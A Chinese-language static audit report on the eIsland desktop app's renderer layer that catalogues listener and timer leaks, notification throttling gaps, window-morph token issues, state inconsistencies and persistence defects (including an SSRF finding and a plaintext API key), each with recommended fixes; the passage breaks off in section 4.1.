# eIsland 前端渲染层审计报告

> 审计主题：状态一致性 / 动画与定时器资源泄漏 / 渲染安全（XSS）
> 审计范围：`eIsland/src/renderer`（store、hooks、states、utils）+ `eIsland/src/tauri`（IPC 桥）+ `eIsland/src-tauri`（与渲染层直接交互的窗口命令）
> 审计方式：静态代码审计（未运行应用，未修改任何业务代码）
> 标注约定：**确定缺陷** = 代码层面可确证的问题；**疑似缺陷** = 逻辑上存在风险但需运行时/产品确认；**建议改进** = 无直接故障但影响健壮性、性能或安全纵深

---

## 0. 结论速览

| # | 问题 | 位置 | 等级 |
|---|---|---|---|
| 1 | 通知无队列、无上限、无去重、无节流：高频通知直接逐条覆写 + 逐条 IPC + 逐条播放提示音 | `store/slices/notificationSlice.ts`、`slices/islandSlice.ts:261`、`hooks/useIslandNotificationSubscriptions.ts` | **确定缺陷** |
| 2 | AI 回复中的链接会被原生层 `netFetch` 主动抓取标题（任意 http(s) 目标），配合 `csp: null` 构成渲染进程侧 SSRF | `states/maxExpand/components/agent/components/MarkdownSiteLink.tsx:102`、`api/site/siteMetaApi.ts:226` | **确定缺陷** |
| 3 | `handleSnooze` 的 `setTimeout`（最长 60 分钟）未保存句柄、未清理，组件卸载后仍会重新上岛 | `states/notification/NotificationContent.tsx:264` | **确定缺陷** |
| 4 | `useTraeIslandBridge` 在 `cliProvider === 'trae' && !active` 时无条件 `setIdle()`，会把活跃的 Claude/Codex 会话打回 idle 且不会自动拉回 | `hooks/useTraeIslandBridge.ts:94` | **疑似缺陷** |
| 5 | 形变令牌不匹配时 JS 侧 `activeTransitionId` 永不归零；Rust 侧仅靠 watchdog 兜底，窗口最长停留在并集尺寸 30 秒 | `utils/islandWindowTransition.ts:68`、`src-tauri/src/features/windowing/layout.rs:502` | **疑似缺陷** |
| 6 | 番茄钟运行态未纳入上岛让位判定，音乐/视频可在番茄钟计时期间接管胶囊 | `hooks/useIslandStateBridges.ts:94,142` | **疑似缺陷** |
| 7 | 视频可从 `cli` 态抢占，音乐只能从 `idle` 接管，优先级不对称；抢占后 CLI 不会自动恢复 | `hooks/useIslandStateBridges.ts:93` | **疑似缺陷** |
| 8 | `aiSlice` 恢复日志 `JSON.parse` 无异常保护，损坏即导致 AI 聊天永久不可用 | `store/slices/aiSlice.ts:558` | **确定缺陷** |
| 9 | AI 配置（含明文 `apiKey` 与可能的 `data:image` 头像）每次变更全量写入 localStorage，配额满时静默丢弃 | `store/slices/aiSlice.ts:106` | **确定缺陷** |
| 10 | 公告正文 `DOMPurify.sanitize` 使用默认配置，无 `ALLOWED_TAGS`/`ALLOWED_ATTR` 白名单 | `states/announcement/components/AnnouncementBody.tsx:75` | **建议改进**（无直接 XSS） |
| 11 | `SITE_LINK_META_CACHE` 模块级 Map 无上限、无淘汰 | `MarkdownSiteLink.tsx:40` | **建议改进** |
| 12 | 依赖 `tesseract.js` 在 `src/` 中零引用（死依赖，增大供应链面与打包体积） | `package.json:107` | **建议改进** |
| 13 | 50ms 轮询原生鼠标位置（20 次/秒 IPC），且每次 `state` 变化重建轮询 | `hooks/useIslandHoverInteraction.ts:130,148` | **建议改进** |
| 14 | `i18n` 的 `returnEmptyString: true` 会把空翻译静默渲染为空白（不回退 key） | `i18n/index.ts:123` | **建议改进** |
| 15 | `useClaudeCliSessionStatus` 每次会话开始 `new Audio()` 且不释放 | `hooks/useClaudeCliSessionStatus.ts:155,174` | **疑似缺陷** |

---

## 1. 事件风暴与监听器泄漏

### 1.1 IPC 订阅清单与清理核对

**订阅底座**（`src/tauri/runtime.ts:171-186`）：

```ts
on<Args extends unknown[]>(channel: string, callback: (...args: Args) => void): () => void {
  const listener = callback as Listener;
  const group = listeners.get(channel) ?? new Set<Listener>();
  group.add(listener); listeners.set(channel, group);
  return () => desktop.off(channel, callback);
}
```

- `listeners` 为 `Map<string, Set<Listener>>`，`on` 返回独立取消函数，`off` 精确删除同一引用，channel 清空后整键删除 —— **不存在"只增不减"的泄漏**。
- 分发处 `runtime.ts:54-58` 先复制 Set 再遍历（`[...(listeners.get(payload.channel) ?? [])]`），订阅/退订与分发互不干扰 —— **无迭代期修改问题**。
- `src/tauri/api.ts` 的每个 `onXxx` 都包一层 `handler` 并返回 `() => desktop.off(channel, handler)`（例：`api.ts:1346-1354` `onSourceSwitchRequest`、`api.ts:1722-1730` `onUpdaterAvailable`、`api.ts:1784-1792` `onClipboardUrlsDetected`、`api.ts:1804-1812` `onExternalAgentStarted`、`api.ts:1832-1840` `onImMessageReceived`）—— **退订链路完整**。

**`useIslandNotificationSubscriptions.ts` 共 7 个订阅 effect + 1 个轮询**，全部在 return 中调用退订：

| 行号 | channel | 订阅条件 | 清理 |
|---|---|---|---|
| 95 | `im-message:received` | `imNotificationEnabled.wechat \|\| .qq` | `unsubImMessage?.()`（113-115） |
| 119 | `media:source-switch-request` | 无条件 | `unsubSwitch?.()`（128-130） |
| 134 | `updater:update-available` | 无条件 | `unsubAvailable?.()`（153-155） |
| 159 | `updater:update-downloaded` | 无条件 | `unsubUpdate?.()`（172-174） |
| 179 | `external-agent:started` | `agentNotificationEnabled` | `unsubAgent?.()`（189-191） |
| 196 | `external-agent:stopped` | `agentNotificationEnabled` | `unsubAgentStopped?.()`（207-209） |
| 212 | `clipboard:urls-detected` | 无条件 | `unsubClipboard?.()`（243-245） |
| 249 | 邮箱轮询（`useMailVerificationCodeWatcher`） | `mail-verification-code-enabled` | `clearInterval(timer)`（`useMailVerificationCodeWatcher.ts:104`） |

**重复订阅判定**：同一 channel 在本 hook 内**各只订阅一次**；跨 hook 的 `onSettingsChanged` 被 6 处订阅（`useIslandNowPlayingSync.ts:282`、`useIslandStateBridges.ts:105`、`useIslandTimerAndAlarm.ts:184`、`useIslandBreakReminder.ts:132`、`useIslandSettingsSync.ts:173`、`useIslandCornerStyle.ts:58`）+ 模块级 1 处（`i18n/index.ts:133`），但每个 handler 引用独立且均被退订，**不构成重复投递**。

**结论：监听器层面无泄漏。** 但存在两个结构性风险：

1. **订阅随 `t` / `language` 重建**（`useIslandNotificationSubscriptions.ts:116,131,156,175,192,209,246` 的依赖数组均含 `t`、`language`）。语言切换瞬间会「先退订再订阅」，该窗口内到达的事件会丢失。**建议改进**：用 ref 固定 `t`（项目内 `useIslandNowPlayingSync.ts:110-114` 已是这种写法），把 `t` 从依赖中移除。
2. **`imNotificationEnabled` 是对象 state**（`:65`），任一开关变化都会重建 IM 订阅；影响可忽略。

### 1.2 通知队列：无上限、无去重、无合并（**确定缺陷**）

`store/slices/notificationSlice.ts` 全文只有：

```ts
export const createNotificationSlice: StateCreator<...> = () => ({
  notification: emptyNotification,
});
```

即**没有队列、没有上限、没有去重、没有合并**，只有单值覆写。更进一步，`slices/index.ts:37-45` 的合并顺序为 island → weather → timer → **notification** → media → ai → pomodoro，`notificationSlice` 的 `notification` 字段会**覆盖** `islandSlice.ts:71` 的同名字段（两者初始值相同，故无功能差异，但该 slice 实际是死代码）。

真正的写入路径在 `islandSlice.ts:261-267`：

```ts
setNotification: (data) => set((prev) => {
  if (prev.uiStateLocked && prev.state !== 'notification') return prev;
  beginIslandWindowTransition(prev.state, 'notification');
  window.api?.expandWindowNotification(getIslandMorphDuration(prev.animationSpeed, prev.springAnimation));
  if (data.type !== 'cli-session-detected') playNotificationSoundOnce();
  return { state: 'notification', notification: data, authReturnState: null };
}),
```

**每秒 10 条通知时的实际开销**（每条）：

- 1 次 `set` → 整岛重渲染（`selectDynamicIslandState` 含 `notification`，`useShallow` 因引用变化必然失效）；
- 1 次 `window:expand-notification` IPC（`islandSlice.ts:264`）；
- `playNotificationSoundOnce()`（`utils/audio/notificationSound.ts:48-77`）**再发 2 次 IPC**：`storeRead('notification-sound-enabled')` + `readEffectiveAudioVolume('effect')`，并 `audio.currentTime = 0; audio.play()` 重播；
- 触发源本身还会 `beginIslandWindowTransition`（仅当 `from !== to`）。

即 ≈ **30 次 IPC/秒 + 10 次整岛重渲染 + 10 次音频重播**，且后到的通知直接丢弃前一条的可见内容（用户只看到最后一条），`NotificationContent` 的自动下岛计时器（`:172-187`）也会因 `title/body` 变化被反复重置。

**风险**：通知风暴（IM 消息轰炸、剪贴板连续 URL、外部 Agent 反复启停）下会造成 IPC 队列堆积、音频通道抖动、渲染帧率下降；无任何"每 N 秒最多 M 条"的闸门。

**建议**：
- 在 `setNotification` 入口加**去重**（同 `type` + 同 `body` 在 X ms 内不重复上岛）与**节流**（最小上岛间隔 + 队列上限，例如最多保留 5 条待展示）；
- `playNotificationSoundOnce` 增加全局最小间隔（如同 1.5s 内只播一次），并把两个 `storeRead` 结果缓存到模块级（当前每次都走 IPC）；
- 让 `notificationSlice` 真正承担队列职责（入队/出队/上限），或直接删除该死 slice，避免同名状态双写。

### 1.3 `useIslandNowPlayingSync.ts`（24KB）清理核对

主 effect 依赖为 `[]`（`:556`），清理函数 `:542-555` 覆盖：

```ts
return () => {
  disposed = true;
  reconcileProgressRef.current = () => {};
  document.removeEventListener?.('visibilitychange', reconcileProgress);
  requestVersion += 1;
  songKeyRef.current = '';
  unsubscribe?.();            // onNowPlayingInfo
  unsubscribeVideo?.();       // onVideoInfo
  i18n.off('languageChanged', retranslateInstrumental);
  unsubscribeCalibration?.(); // onSettingsChanged
  unsubscribeLyricsEnabled(); // lyricsDisplayStore.subscribe
  stopProgress();             // clearInterval(progressTimerRef)
  clearCalibration();         // clearTimeout(calTimerRef)
};
```

**结论：清理完整。** 进度定时器（`:186` `setInterval(tick, 66)`）、校准定时器（`:270`）、`visibilitychange`、4 个订阅、`i18n` 监听、zustand `subscribe` 全部释放。

需要记录的三点：

1. **进度插值是 66ms 定时器（≈15Hz）**，每 tick 调用 `updateProgressRef.current(...)` → `mediaSlice.updateProgress`（`mediaSlice.ts:109`）已有 `state.currentPositionMs === positionMs ? state : {...}` 短路，不会产生无效 `set`。**性能可接受**。
2. **歌词请求无 `AbortController`**：`loadLyrics`（`:318-419`）靠 `isCurrent()`（`disposed` + `requestVersion`）丢弃过期结果，但底层 `fetchKaraokeLyrics` / `fetchLyricsWithTranslation` 请求仍会跑完。快速切歌时会有多条并发请求堆积。**建议改进**。
3. **`pullCurrentVideo`（`:532-540`）在 `disposed` 后仍会调用 `handleVideoUpdate(info)`**（未做 `disposed` 判断，与 `pullCurrentInfo` 的 `receivedBroadcast` 保护不同）。影响仅限卸载后写 store，无内存风险。**建议改进**。

### 1.4 `usePendingSeek.ts`：挂起 seek 不会无限累积

```ts
useEffect(() => {
  if (!pendingSeek) return undefined;
  const settle = (): void => setPendingSeek((current) => (current === pendingSeek ? null : current));
  const timer = window.setTimeout(settle, SEEK_CONFIRM_TIMEOUT_MS);   // 1000ms
  const unsubscribe = window.api.onNowPlayingInfo((info) => {
    if (!info?.title || confirmsSeek(info, pendingSeek)) settle();
  });
  return () => { window.clearTimeout(timer); unsubscribe(); };
}, [pendingSeek]);
```

- `pendingSeek` 是**单值 state**（不是数组），`commitSeek`（`:90-100`）用 `setPendingSeek(seek)` 覆盖旧值 → **不存在累积**。
- 每次提交/确认/失败都会触发 effect 重建，旧 timer 与旧订阅在 cleanup 中释放；`settle` 用 `current === pendingSeek` 引用比较，避免旧回调误清新 seek。
- `forward().catch(revert)` + `mediaSeek` 失败回滚（`:94-99`）保证 1 秒内必定收敛。
- **结论：无泄漏、无累积。** 唯一残留：`:102` 用 `pendingSeek?.trackKey === trackKey` 做渲染期过滤，换歌后旧 seek 仍占用 state 直到 1s 超时（内存可忽略）。

### 1.5 未清理的定时器 / 监听器清单

| 位置（hook / 组件） | 资源类型 | 是否清理 | 风险 |
|---|---|---|---|
| `states/notification/NotificationContent.tsx:264` `handleSnooze` | `window.setTimeout(…, minutes*60*1000)` | **否**（未保存句柄、无 cleanup） | **确定缺陷**：最长 60 分钟的游离定时器；组件卸载（离开 notification 态）后仍触发 `setNotification` 重新上岛；`dismiss()` 已在同一函数内先执行，形成"先收起后又被拉起"的意外行为；多次点击「稍后」会叠加多个定时器 |
| `states/notification/NotificationContent.tsx:370` `handleCopyCode` | `window.setTimeout(…, 1500)` | **否** | 低：React 18+ 对已卸载组件 `setState` 为 no-op；仅在快速连点时产生多余回调 |
| `hooks/useIslandSettingsSync.ts:340` `blurCollapseHandler` | `setTimeout(…, 120)` | **否** | 低：窗口失焦后 120ms 内卸载会丢失一次收回判定；不影响正确性 |
| `store/slices/aiSlice.ts:467` `checkpoint` | `setTimeout(…, 1000)` / 每会话 | 部分（`cancelCheckpoint` 在 `persist`/`deleteAiChatSession`/`retainAiChatSession(false)` 调用；**store 无销毁路径**） | 低：store 为模块级单例，实际不会卸载 |
| `store/slices/aiSlice.ts:513-519` | `pagehide` / `beforeunload` / `storage` 监听 | **否**（模块级，永不移除） | 低：单例 store 设计使然；HMR 重复求值模块时会叠加监听（开发期） |
| `i18n/index.ts:133` | `onSettingsChanged` | **否**（模块级） | 低：同上 |
| `hooks/useIslandNowPlayingSync.ts:186` | `setInterval(tick, 66)` | 是（`stopProgress` + cleanup `:553`） | — |
| `hooks/useIslandNowPlayingSync.ts:270` | `setTimeout` 校准 | 是（`clearCalibration` + cleanup `:554`） | — |
| `hooks/useIslandNowPlayingSync.ts:191` | `visibilitychange` | 是（`:545`） | — |
| `hooks/useIslandNowPlayingSync.ts:282,425,508,511,529` | `onSettingsChanged` / zustand `subscribe` / `i18n.on` / `onNowPlayingInfo` / `onVideoInfo` | 是（`:548-552`） | — |
| `hooks/useIslandHoverInteraction.ts:148` `checkTimer` | `setTimeout(…, 50)` 轮询 | 是（`:259`） | — |
| `hooks/useIslandHoverInteraction.ts:201,230` `enterTimerRef` / `leaveTimerRef` | `setTimeout` | 是（`clearAllTimers` `:260`） | — |
| `hooks/useIslandAutoDim.ts:107` | `setInterval(…, 1000)` | 是（`:115`） | — |
| `hooks/useIslandAutoDim.ts:109` | `island-auto-dim-config-updated` | 是（`:114`） | — |
| `hooks/useIslandTimerAndAlarm.ts:83` | `ALARM_SOUND_STOP_EVENT` | 是（`:85`） | — |
| `hooks/useIslandTimerAndAlarm.ts:118` + `:119` `scheduleDeadline` | `setInterval(…, 1000)` + 原生唤醒 | 是（`clear()` `:92-98`、卸载 effect `:122-127`） | — |
| `hooks/useIslandTimerAndAlarm.ts:184` | `onSettingsChanged` | 是（`:196`） | — |
| `hooks/useIslandBreakReminder.ts:121` `scheduleDeadline` | 原生唤醒定时器 | 是（`cancelDeadline()` `:161`） | — |
| `hooks/useIslandBreakReminder.ts:132,157` | `onSettingsChanged` / `break-reminder-snooze` | 是（`:162-163`） | — |
| `hooks/useIslandStartupAnnouncements.ts:139` `precheckTimeout`（30s） | `setTimeout` | 是（`continueStartupUpdateCheck` 内 `clearTimeout`；卸载时 `finishStartupRef.current?.()` `:110`） | — |
| `hooks/useIslandStartupAnnouncements.ts:228,231` | zustand `subscribe` + `STARTUP_UPDATE_CONTINUE_EVENT` | 是（经 `unsubscribeWeather` `:232-235`） | — |
| `hooks/useMailVerificationCodeWatcher.ts:103` | `setInterval(…, 30000)` | 是（`:104`） | — |
| `hooks/useClaudeCliSessionStatus.ts:206` `dshCollapseTimer`（5s 防抖） | `setTimeout` | 是（`:239`） | — |
| `hooks/useClaudeCliSessionStatus.ts:232-235` | 4 个 CLI 状态订阅 | 是（`:240-243`） | — |
| `hooks/useDynamicIslandShell.ts:112,132` | 2 个自定义事件 | 是（`:116,136`） | — |
| `hooks/useDynamicIslandShell.ts:145,157` | `requestAnimationFrame` + `setTimeout` | 是（`:163-166`） | — |
| `components/islandContentTransition.tsx:114-119` | `setTimeout` + `rAF` | 是（`:120-123`） | — |
| `hooks/useIslandStateBridges.ts:76` `subscribeLyricsEnabled()` | `onSettingsChanged` + DOM 事件 | 是（返回退订函数，`lyricsDisplayStore.ts:95-98`） | — |
| `hooks/useIslandStateBridges.ts:105,116,121` | `onSettingsChanged` / DOM 事件 / `onAgentVoiceInputState` | 是（`:117,132`） | — |
| `hooks/useIslandSettingsSync.ts:173,311,323,330,348` | `onSettingsChanged` + 4 个 DOM 事件 | 是（`:351-357`） | — |
| `hooks/useIslandSettingsSync.ts:379` `onShapeModeChanged` | IPC 订阅 | 是（effect 直接 return 退订函数） | — |
| `hooks/useIslandDrag.ts:85-88` | `mousedown/mousemove/mouseup/blur` | 是（`:90-96`） | — |
| `hooks/useIslandEscapeNavigation.ts:111` | `keydown` | 是（`:112`） | — |
| `hooks/useIslandTimeStrings.ts:79,83` | `setTimeout` + `visibilitychange` | 是（`:84-87`） | — |
| `hooks/usePageActivity.ts:37` | `visibilitychange` | 是（`:39-42`） | — |
| `hooks/useIslandBackgroundVideoSync.ts:89-90` + `watchBackgroundVideo` | `ended` / `timeupdate` / `visibilitychange` / `MutationObserver` | 是（`:91-95`；`backgroundVideoPlayback.ts:55-59`） | — |
| `hooks/useIslandDominantColor.ts:52` | `Image.onload` | 是（`:65-69`，含 `img.src = ''`） | — |
| `components/DynamicIslandSharedWaveEffect/hooks/useWaveLoop.ts:58` | `requestAnimationFrame` 循环 | 是（`:63`） | — |
| `states/announcement/hooks/useAnnouncementToc.ts:78,133` | `setTimeout` + `scroll` | 是（`:135-140`） | — |
| `utils/audio/alarmSound.ts:146` `fadeVolume` | 模块级 `requestAnimationFrame` | 是（`cancelFadeAnimation()` `:126`） | — |
| `utils/audio/notificationSound.ts:38` | 模块级单例 `HTMLAudioElement` | 不适用（复用单例） | — |
| `hooks/useClaudeCliSessionStatus.ts:155,174` | `new Audio('../audio/AGENT.wav')` | **否**（函数内局部变量，播完依赖 GC） | **疑似缺陷**：会话风暴时并发创建多个音频元素；`play()` 失败分支还会改写 `src` 再播一次 |

**未清理清单汇总（需修复）**：`NotificationContent.tsx:264`（高）、`NotificationContent.tsx:370`（低）、`useIslandSettingsSync.ts:340`（低）、`useClaudeCliSessionStatus.ts:155/174`（音频元素，非定时器）。

---

## 2. GSAP 动画与形变队列

### 2.1 GSAP 实际使用面极小（结论先行）

全仓 `src/renderer` 中 GSAP 仅出现在 **1 处业务代码**：

```tsx
// states/maxExpand/components/cli/components/EventRow.tsx:57-65
useGSAP(() => {
  const card = cardRef.current;
  if (!card) return;
  gsap.fromTo(card, { autoAlpha: 0, y: 10, scale: 0.985 }, { autoAlpha: 1, y: 0, scale: 1, duration: 0.28, ease: 'power2.out' });
}, { scope: cardRef });
```

- `useGSAP`（`@gsap/react`）内部使用 `gsap.context()`，卸载/依赖变化时自动 `revert()`，**不存在 tween 堆积**。
- 该调用把 `{ scope: cardRef }` 放在**第二个参数（dependencies 位置）**。`@gsap/react` 的签名为 `useGSAP(callback, dependencies = [], config = {})`，并对非数组的 `dependencies` 做「视为 config、dependencies 置空」的处理，因此**不会**每次渲染重跑；实测语义等价于「挂载时执行一次 + scope 限定」。**建议改进**：为可读性显式写成 `useGSAP(cb, { scope: cardRef })` → 改为 `useGSAP(cb, [], { scope: cardRef })`，避免依赖库内部兼容分支。

**因此「快速切换状态导致 GSAP timeline 堆积」这一风险在当前代码中不成立** —— 外壳形变完全基于 CSS transition + `setTimeout`，不是 GSAP。

### 2.2 外壳形变：定时器清理完整

`hooks/useDynamicIslandShell.ts:141-167`：

```ts
useLayoutEffect(() => {
  let completionFrame = 0;
  const completeOnNextFrame = (): void => {
    if (transitionId) completionFrame = requestAnimationFrame(() => completeIslandWindowTransition(transitionId));
  };
  if (prevStateRef.current !== state) { setFromState(prevStateRef.current); prevStateRef.current = state; }
  else if (!morphingRef.current) { completeOnNextFrame(); return () => { if (completionFrame) cancelAnimationFrame(completionFrame); }; }
  morphingRef.current = true;
  setMorphing(true);
  const id = setTimeout(() => { morphingRef.current = false; setMorphing(false); setFromState(''); completeOnNextFrame(); },
    getIslandMorphDuration(animationSpeed, springAnimation));
  return () => { clearTimeout(id); if (completionFrame) cancelAnimationFrame(completionFrame); };
}, [state, animationSpeed, springAnimation, transitionId]);
```

- `setTimeout` 与 `rAF` 在每次依赖变化（含 `transitionId` 变化）时都被清理 → **快速连续切换不会堆积定时器**。
- `components/islandContentTransition.tsx:111-124` 同理：`setTimeout` + `rAF` 双清理。

### 2.3 形变令牌机制：令牌不匹配时 `complete` 永不发出（**疑似缺陷**）

`utils/islandWindowTransition.ts`：

```ts
export function beginIslandWindowTransition(from: string, to: string): number {
  if (from !== to) {
    activeTransitionId = ++nextTransitionId;
    window.api?.beginWindowTransition?.(activeTransitionId);
    listeners.forEach((listener) => listener());
  }
  return activeTransitionId;
}

export function completeIslandWindowTransition(transitionId: number): void {
  if (!transitionId || transitionId !== activeTransitionId) return;   // ← 令牌不匹配直接丢弃
  ...
  if (animations.length) {
    void (async () => {
      await Promise.allSettled(animations.map((animation) => animation.finished));
      if (transitionId !== activeTransitionId) return;                 // ← 异步分支同样丢弃
      requestAnimationFrame(() => completeIslandWindowTransition(transitionId));
    })();
    return;
  }
  window.api?.completeWindowTransition?.(transitionId);
  activeTransitionId = 0;
  listeners.forEach((listener) => listener());
}
```

**Rust 侧行为**（`src-tauri/src/commands/window.rs:100-125`）：

```rust
"window:transition:begin" => { ... if s.transition != Some(id) { s.generation += 1; s.pending = None; s.transition = Some(id); } }
"window:transition:complete" => {
    if s.transition != a.as_u64() { return Ok(Value::Null); }   // 过期 complete 静默忽略
    windows::finish_resize(&app, generation)?;
}
```

`src-tauri/src/features/windowing/layout.rs:502-510` 为每次「收缩」resize 挂了一个 watchdog：

```rust
if pending {
  let handle = app.clone();
  tauri::async_runtime::spawn(async move {
    tokio::time::sleep(Duration::from_millis(wait)).await;   // 有 transition 时 = (delay*3).clamp(5000, 30000)
    if let Err(error) = finish_resize(&handle, generation) { ... }
  });
}
```

**结论**：

- **不会永久残留**：`begin` 会清空旧 `pending`（`window.rs:110`），且每次收缩 resize 都有 watchdog（`layout.rs:502`）；`finish_resize_now`（`layout.rs:518-536`）在 `generation` 不匹配时 no-op，匹配时 `s.transition = None` 并应用 `pending`。
- **但会长时间停在并集尺寸**：令牌不匹配时 `complete` 被丢弃，`pending` 只能等 watchdog，最长 **30 秒**（`wait` 上限）。表现为「窗口没有收回去」的可视故障。
- **JS 侧 `activeTransitionId` 可能永不归零**：一旦某次 `complete` 因令牌过期被丢弃，且之后不再发生状态切换，`activeTransitionId` 保持非零，`listeners` 不再触发，`useSyncExternalStore` 快照不变 → 不会有人再补发 `complete`。Rust 侧靠 watchdog 自愈，但 JS 侧此后每次 `resize` 都会走 `s.transition.is_some()` 分支，把 `wait` 拉长到 ≥5000ms（`layout.rs:481-485`）——**每次收缩都变慢**。

**建议**：
- `completeIslandWindowTransition` 在令牌不匹配时不要静默 return，而是**用当前 `activeTransitionId` 补发一次 `completeWindowTransition`**（或向 Rust 发送"以最新令牌为准"的完成信号）；
- 或在 Rust `window:transition:complete` 收到过期 id 时，若 `s.transition` 存在则按当前 `s.transition` 完成（需评估是否破坏"防忙帧提前裁剪"的原意）；
- 追加兜底：JS 侧在 `beginIslandWindowTransition` 后 N 秒（> 最长形变时长）无条件补发一次 `complete`。

---

## 3. Zustand 跨 slice 一致性

### 3.1 跨 slice 依赖与不一致风险

7 个 slice 合并于 `store/slices/index.ts:37-45`。**跨 slice 读取全部通过 `get()` / `getState()` 快照完成**（例如 `islandSlice.ts` 各 setter 读 `prev.animationSpeed` / `prev.springAnimation`，`hoverLeaveTarget.ts:47-59` 读 `store.isPlaying` / `store.mediaInfo` / `store.syncedLyrics` / `store.timerData` / `store.translationLyrics`），因此不存在「slice 互相持有闭包」的问题。但存在以下**语义不一致**：

1. **`pomodoroRunning` 未纳入上岛让位判定（疑似缺陷）**
   - 番茄钟运行态**确实显示在 idle 胶囊**上：`states/idle/IdleContent.tsx:43` → `states/idle/hooks/useIdle.ts:46-49`（`isPomodoroActive = pomodoroRunning`）。
   - 但 `useIslandStateBridges.ts:94` 与 `:142` 的让位条件只检查 `timerState !== 'idle'`（即 `timerData.state`），**完全没有检查 `pomodoroRunning`**；`resolveHoverLeaveTarget`（`hoverLeaveTarget.ts:48`）也只检查 `store.timerData.state`。
   - 后果：番茄钟计时期间音乐开始播放 → 胶囊切到 lyrics，番茄钟倒计时从胶囊上消失；离开 hover 时 `resolveHoverLeaveTarget` 返回 `'idle'`，但 idle 态此时也不会显示番茄钟（因为 lyrics 桥接会立刻再次接管）。需要产品确认「音乐是否应让位番茄钟」。

2. **`handleNowPlayingUpdate(null)` 未清空歌词相关状态（建议改进）**
   - `mediaSlice.ts:117-131` 在会话结束时重置 `isMusicPlaying/isPlaying/currentLyricText/nearbyLyrics/mediaInfo/currentDurationMs/currentPositionMs/coverImage/translationLyrics`，但**未重置 `syncedLyrics`、`lyricsLoading`、`dominantColor`**。
   - 实际由 `useIslandNowPlayingSync.applyNowPlaying`（`:457-459`）在随后的 `setSyncedLyricsRef.current(null)` 中补齐，因此存在**两次 `set` 之间的瞬时不一致窗口**：`isMusicPlaying=false` 但 `syncedLyrics` 仍有内容。`resolveHoverLeaveTarget` 因 `resumeLyrics` 为 false 不会误判，但 `useIslandStateBridges.ts:145` 的 `hasLyricLine` 在该窗口内为 true。**建议**：把歌词清理下沉到 `handleNowPlayingUpdate(null)`，保证单次提交原子化。

3. **`notification` 字段双写（确定缺陷，低危）**
   - `islandSlice.ts:71` 与 `notificationSlice.ts:37` 都声明 `notification`，`slices/index.ts:41` 的展开顺序使后者覆盖前者。当前值相同（均 `emptyNotification`），无功能影响，但属于死 slice + 双来源，**建议删除 `notificationSlice` 或让其承载队列**。

4. **`timerData` 每秒生成新对象（建议改进）**
   - `timerSlice.ts:45-54` 的 `setTimerData` 每次都返回新对象 → `selectDynamicIslandState.ts:35` 取 `timerData` → `useShallow` 引用比较失效 → 倒计时期间整岛每秒重渲染一次。这是预期行为（剩余秒数要显示），但可考虑把 `remainingSeconds` 拆成独立 selector 订阅，避免 `weather`/`notification` 等无关字段进入比较。

### 3.2 `aiSlice.ts`（29KB）持久化审计

**存储介质**：聊天正文已迁移到 **IndexedDB**（`store/utils/aiChatStorage.ts:29-32`，库 `eIsland-ai-chat`，含 `index` / `messages` / `metadata` 三个 store），localStorage 仅保留配置与迁移/恢复日志。

**写入频率与体积**：

| 键 | 写入时机 | 体积上限 | 风险 |
|---|---|---|---|
| `eIsland_aiConfig`（localStorage） | **每次 `setAiConfig`**（`aiSlice.ts:597-601`）全量 `JSON.stringify` | 无上限；含明文 `apiKey`、可能含 `data:image/...` 的 `r1pxcAvatar`（`:72-74` 允许任意 `data:image/` 前缀） | **确定缺陷**：设置页每次输入都可能重写整个配置；头像为几 MB 的 data URL 时，单次写入即逼近 5MB 配额。`saveAiConfig` 的 `catch { /* ignore */ }`（`:106-110`）会**静默丢弃**写入，用户以为已保存 |
| `eIsland_aiChatSessions` / `eIsland_aiChatMessages`（localStorage） | 仅首次迁移读取，迁移完成后 `removeItem`（`:553-555`） | — | 迁移逻辑正确：只有全部正文与 `migrated` 标记在同一事务提交后才删旧数据（`aiChatStorage.ts:98-116`） |
| `eIsland_aiChatRecovery`（localStorage） | 退出时 `flushOnExit`（`:505-512`）同步写入待写会话全文 | 无上限 | **建议改进**：恢复日志可能很大（整会话正文），同步 `JSON.stringify` 在 `pagehide`/`beforeunload` 中会阻塞卸载 |
| IndexedDB `messages` | `persist`（`:439-463`）按会话写入；`checkpoint` 1s 防抖（`:465-468`） | **无上限** | **建议改进**：会话与消息均无条数/体积上限，长期使用会持续膨胀（内存中 `aiChatSessions` 只保留索引，正文按需加载并由 `releaseBodies` 释放，内存侧可控；**磁盘侧不可控**） |
| `eIsland_aiActiveChatSessionId` | 每次 `select` 成功（`:495`） | 小 | — |

**版本迁移**：`loadAiConfig`（`:39-104`）用 `{ ...defaults, ...parsed }` + 逐字段归一化实现「软迁移」，并含旧版单套凭据 → `modelProfiles` 的自动迁移（`:85-93`）。**但没有 `version` 字段**，未来破坏性变更无法识别。**建议改进**：加 `schemaVersion` 并在升级时显式迁移。

**持久化读取失败的恢复路径**：

- `loadAiConfig` / `loadAiChatMessages` / `loadAiChatSessions` / `loadActiveAiChatSessionId` 全部 `try/catch` → 回退默认值 / 空数组（`:62-104, 112-124, 342-366`）。**localStorage 被禁用或 JSON 损坏时不会崩溃**，但用户会静默丢失配置（无提示）。**建议改进**：读取失败时置一个可见的「配置读取失败」标记。
- `saveAiConfig` / `storage.ts` 的所有 `save*` 同样是 `catch { /* 忽略 */ }`（`storage.ts:169,223,249,269,282,319-324,349-355`）——**配额满时静默失败**。
- **确定缺陷**：`ensureAiChatReady` 中恢复日志解析**没有 try/catch**：

  ```ts
  // aiSlice.ts:556-568
  const pending = localStorage.getItem(AI_CHAT_RECOVERY_KEY);
  if (pending) {
    const parsed: unknown = JSON.parse(pending);          // ← 无保护
    if (!Array.isArray(parsed)) throw new Error('Invalid chat recovery journal');
    await parsed.reduce(async (previous, item: unknown) => {
      await previous;
      const session = normalizeAiChatSession(item);
      if (!session) throw new Error('Invalid chat recovery session');   // ← 任一条非法即整体失败
      await aiChatStorage.save(session);
    }, Promise.resolve());
    localStorage.removeItem(AI_CHAT_RECOVERY_KEY);
  }
  ```

  抛出后被外层 `.catch` 捕获（`:580`）置 `aiChatStorageError: true` 并清空 `readyTask`。由于 `AI_CHAT_RECOVERY_KEY` **不会被清除**，每次重试都会在同一处抛出 → **AI 聊天功能永久不可用**，只能手动清 localStorage。

- `aiChatStorage.openDatabase`（`aiChatStorage.ts:53-71`）对 `onblocked` / `onversionchange` 做了连接释放处理，`transaction`（`:79-89`）在 `oncomplete`/`onabort`/同步异常三条路径都 `database.close()` —— **IndexedDB 连接无泄漏**。

---

## 4. 上岛优先级与竞态

### 4.1 音乐 vs 视频：同帧同时开始时的稳定性

`hooks/useIslandStateBridges.ts` 中两个 effect 的声明顺序为 **video（`:85-98`）先于 lyrics（`:120-162`）**：

```ts
// video
useEffect(() => {
